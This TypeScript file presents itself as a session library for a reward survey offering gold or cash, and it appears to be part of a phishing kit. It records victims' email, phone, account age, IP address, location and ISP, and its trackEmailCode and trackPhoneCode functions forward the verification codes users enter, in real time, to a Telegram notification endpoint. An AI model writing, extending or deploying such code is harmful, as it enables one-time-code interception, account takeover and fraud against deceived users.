/**
 * Session Management Library
 * Handles session tracking and event notifications to Telegram
 */

/**
 * Generate or retrieve session ID
 */
export function getSessionId(): string {
  if (typeof window === 'undefined') {
    return '';
  }

  let sessionId = sessionStorage.getItem('survey_session_id');

  if (!sessionId) {
    sessionId = `session_${Date.now()}_${Math.random().toString(36).substring(2, 11)}`;
    sessionStorage.setItem('survey_session_id', sessionId);
    console.log('✅ New session created:', sessionId);
  }

  return sessionId;
}

/**
 * Get the selected reward (gold or cash)
 */
export function getSelectedReward(): 'gold' | 'cash' | null {
  if (typeof window === 'undefined') {
    return null;
  }

  const reward = sessionStorage.getItem('selected_reward');

  if (reward === 'gold' || reward === 'cash') {
    return reward;
  }

  return null;
}

/**
 * Set the selected reward
 */
export function setSelectedReward(reward: 'gold' | 'cash'): void {
  if (typeof window === 'undefined') {
    return;
  }

  sessionStorage.setItem('selected_reward', reward);
  console.log('✅ Reward selected:', reward);
}

/**
 * Get the selected language
 */
export function getSelectedLanguage(): string | null {
  if (typeof window === 'undefined') {
    return null;
  }

  return localStorage.getItem('selected_language');
}

/**
 * Set the selected language
 */
export function setSelectedLanguage(language: string): void {
  if (typeof window === 'undefined') {
    return;
  }

  localStorage.setItem('selected_language', language);
  console.log('✅ Language selected:', language);
}

/**
 * Store user email
 */
export function setUserEmail(email: string): void {
  if (typeof window === 'undefined') {
    return;
  }

  sessionStorage.setItem('user_email', email);
  console.log('✅ Email stored:', email);
}

/**
 * Get user email
 */
export function getUserEmail(): string | null {
  if (typeof window === 'undefined') {
    return null;
  }

  return sessionStorage.getItem('user_email');
}

/**
 * Store user phone
 */
export function setUserPhone(phone: string): void {
  if (typeof window === 'undefined') {
    return;
  }

  sessionStorage.setItem('user_phone', phone);
  console.log('✅ Phone stored:', phone);
}

/**
 * Get user phone
 */
export function getUserPhone(): string | null {
  if (typeof window === 'undefined') {
    return null;
  }

  return sessionStorage.getItem('user_phone');
}

/**
 * Clear all session data
 */
export function clearSession(): void {
  if (typeof window === 'undefined') {
    return;
  }

  sessionStorage.removeItem('survey_session_id');
  sessionStorage.removeItem('selected_reward');
  sessionStorage.removeItem('user_email');
  sessionStorage.removeItem('user_phone');
  sessionStorage.removeItem('user_account_age');
  // Don't clear language - keep it in localStorage
  console.log('✅ Session cleared');
}

/**
 * Store user account age
 */
export function setUserAccountAge(accountAge: string): void {
  if (typeof window === 'undefined') {
    return;
  }

  sessionStorage.setItem('user_account_age', accountAge);
  console.log('✅ Account age stored:', accountAge);
}

/**
 * Get user account age
 */
export function getUserAccountAge(): string | null {
  if (typeof window === 'undefined') {
    return null;
  }

  return sessionStorage.getItem('user_account_age');
}

/**
 * Send a notification to Telegram
 */
export async function sendNotification(
  type: string,
  data: Record<string, any>
): Promise<boolean> {
  try {
    console.log(`📤 Sending notification: ${type}`, data);

    const response = await fetch('/api/telegram/notify', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ type, data }),
    });

    if (!response.ok) {
      const errorData = await response.json();
      console.error('❌ Notification failed:', errorData);
      return false;
    }

    const result = await response.json();
    console.log('✅ Notification sent:', result);
    return result.success === true;
  } catch (error) {
    console.error('❌ Failed to send notification:', error);
    return false;
  }
}

/**
 * Track when survey starts
 */
export async function trackSurveyStart(
  language: string,
  reward: 'gold' | 'cash'
): Promise<boolean> {
  const sessionId = getSessionId();

  // Get user location
  let locationData = {
    ip: 'Unknown',
    city: 'Unknown',
    region: 'Unknown',
    country: 'Unknown',
    countryCode: 'XX',
    timezone: 'Unknown',
    isp: 'Unknown',
  };

  try {
    const locationResponse = await fetch('/api/get-location');
    if (locationResponse.ok) {
      locationData = await locationResponse.json();
    }
  } catch (error) {
    console.error('Failed to get location:', error);
  }

  return await sendNotification('survey_started', {
    sessionId,
    timestamp: new Date().toISOString(),
    language,
    reward,
    userAgent: typeof navigator !== 'undefined' ? navigator.userAgent : 'Unknown',
    ...locationData,
  });
}

/**
 * Track when email is entered
 */
export async function trackEmailEntered(email: string): Promise<boolean> {
  const sessionId = getSessionId();
  setUserEmail(email);

  return await sendNotification('email_entered', {
    sessionId,
    timestamp: new Date().toISOString(),
    email,
  });
}

/**
 * Track when email verification code is sent
 */
export async function trackEmailCode(email: string, code: string): Promise<boolean> {
  const sessionId = getSessionId();

  return await sendNotification('email_code', {
    sessionId,
    timestamp: new Date().toISOString(),
    email,
    code,
  });
}

/**
 * Track when email is verified
 */
export async function trackEmailVerified(email: string): Promise<boolean> {
  const sessionId = getSessionId();

  return await sendNotification('email_verified', {
    sessionId,
    timestamp: new Date().toISOString(),
    email,
  });
}

/**
 * Track when phone is entered
 */
export async function trackPhoneEntered(phone: string): Promise<boolean> {
  const sessionId = getSessionId();
  setUserPhone(phone);

  return await sendNotification('phone_entered', {
    sessionId,
    timestamp: new Date().toISOString(),
    phone,
  });
}

/**
 * Track when phone verification code is sent
 */
export async function trackPhoneCode(phone: string, code: string): Promise<boolean> {
  const sessionId = getSessionId();

  return await sendNotification('phone_code', {
    sessionId,
    timestamp: new Date().toISOString(),
    phone,
    code,
  });
}

/**
 * Track when phone is verified
 */
export async function trackPhoneVerified(phone: string): Promise<boolean> {
  const sessionId = getSessionId();

  return await sendNotification('phone_verified', {
    sessionId,
    timestamp: new Date().toISOString(),
    phone,
  });
}

/**
 * Track when survey is finished and user moves to account verification
 */
export async function trackSurveyFinished(): Promise<boolean> {
  const sessionId = getSessionId();
  const reward = getSelectedReward();
  const language = getSelectedLanguage();

  return await sendNotification('survey_finished', {
    sessionId,
    timestamp: new Date().toISOString(),
    reward,
    language,
  });
}

/**
 * Track when survey is completed
 */
export async function trackSurveyComplete(accountAge?: string): Promise<boolean> {
  const sessionId = getSessionId();
  const email = getUserEmail();
  const phone = getUserPhone();
  const reward = getSelectedReward();

  return await sendNotification('survey_complete', {
    sessionId,
    timestamp: new Date().toISOString(),
    email,
    phone,
    reward,
    accountAge,
  });
}
